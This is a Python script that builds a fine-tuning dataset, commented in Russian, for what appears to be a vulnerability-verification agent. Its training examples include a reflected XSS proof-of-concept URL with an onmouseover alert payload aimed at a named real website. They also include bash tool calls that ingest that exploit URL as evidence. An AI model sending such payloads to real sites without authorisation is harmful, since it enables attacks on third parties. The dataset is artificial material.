#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""SFT round 13 (v26): корпус r10 + формулировки, без перекоса в tool_call.

Разбор v25 (12/20, 3 срыва `incomplete GLM tool call`): шесть записей были
оформлены как вопрос «что делаешь?» с ответом-вызовом инструмента. Модель
выучила «на любой вопрос — вызов» и на текстовых задачах начала писать
<tool_call>, что Ollama отклоняет.

Здесь правило отделено от действия:
  * правило поведения (не повторять упавший вызов, брать URL дословно,
    одна регистрация, точные числа) — текстом, без вызова;
  * сам вызов — только там, где пользователь прямо просит выполнить ingest,
    и всегда с полными URL из контекста.
"""
import json
import os
import random

import build_sft11 as b11
import build_sft9 as b9

DST = "/root/datasets/sft13"
add = b9.add
TOOLS = b9.TOOLS

BASE = "https://wondertech.ua/cables?extra_fields_sl%5Bexport_43%5D%5Bmin%5D=11/2011"
EXP = BASE + "%22%20onmouseover%3D%22alert(1)%22"
ACCEPT_OUT = ("baseline: code=200 size=218950 onmouseover=0 alerts=0 baseline_url=%s "
              "exploit: code=200 size=219267 onmouseover=9 alerts=9 exploit_url=%s sink: <link ...>"
              % (BASE, EXP))

for user, text in [
    ("Вывод шага 1: %s\nЧто нельзя подставлять в ingest вместо exploit-URL?" % ACCEPT_OUT,
     "Нельзя подставлять \".\", корень сайта или любой сокращённый URL: ingest скачает не то "
     "и вернёт FETCH_FAILED. Нужен exploit_url из вывода целиком, вместе с query и payload."),
    ("Вызов ingest упал: curl: (27) URL rejected: Bad hostname. Твои действия?",
     "Не повторяю тот же вызов: ошибка в аргументе. Беру exploit_url из вывода шага 1 "
     "дословно и вызываю ingest один раз с правильной парой."),
    ("Можно ли заменить evidence_request_ids идентификатором сессии ses_…?",
     "Нет. evidence ids — только значения вида req_… из вывода ingest. С id сессии панель "
     "отклонит находку: «supplied evidence_request_ids do not exist»."),
    ("Сколько раз регистрировать одну находку и что делать при duplicate registration?",
     "Один раз. При duplicate registration повторный вызов не делаю: дубль уже создан, "
     "перехожу к отчёту."),
]:
    add("style", user, {"text": text})

for user, text in [
    ("Шаг 1 вернул: %s\n\nВыполни ingest этой пары: обе ссылки возьми из вывода дословно." % ACCEPT_OUT,
     {"text": "Беру обе ссылки из вывода шага 1 целиком.",
      "tool_calls": [{"type": "function", "function": {
          "name": "bash",
          "arguments": {"command": 'python3 /root/evidence_ingest.py ses_example123 "%s" "%s" onmouseover'
                                  % (BASE, EXP),
                        "description": "Сбор улик по паре baseline и exploit"}}}]}),
    ("Собери улики ingest-скриптом для пары из вывода: baseline_url=%s exploit_url=%s"
     % (BASE, EXP),
     {"text": "Обе ссылки копирую дословно, без сокращений.",
      "tool_calls": [{"type": "function", "function": {
          "name": "bash",
          "arguments": {"command": 'python3 /root/evidence_ingest.py ses_example123 "%s" "%s" onmouseover'
                                  % (BASE, EXP),
                        "description": "Сбор улик по паре baseline и exploit"}}}]}),
]:
    add("args", user, text, tools=TOOLS)


def main():
    n_adv = b11.collect_advance()
    os.makedirs(DST, exist_ok=True)
    rng = random.Random(2626)
    rows = list(b9.ROWS)
    rng.shuffle(rows)
    n_val = max(24, len(rows) // 8)
    val, train = rows[:n_val], rows[n_val:]
    for name, part in (("train", train), ("val", val)):
        with open("%s/%s.jsonl" % (DST, name), "w", encoding="utf-8") as f:
            for r in part:
                f.write(json.dumps(r, ensure_ascii=False) + "\n")
    out = {"train": len(train), "val": len(val), "advance": n_adv,
           "kinds": {k: sum(1 for r in rows if r["kind"] == k)
                     for k in sorted({r["kind"] for r in rows})},
           "empty_assistant": sum(1 for r in rows for m in r["messages"]
                                  if m["role"] == "assistant"
                                  and not str(m.get("content") or "").strip())}
    json.dump(out, open(DST + "/stats.json", "w", encoding="utf-8"),
              ensure_ascii=False, indent=1)
    print(json.dumps(out, ensure_ascii=False, indent=1))


if __name__ == "__main__":
    main()
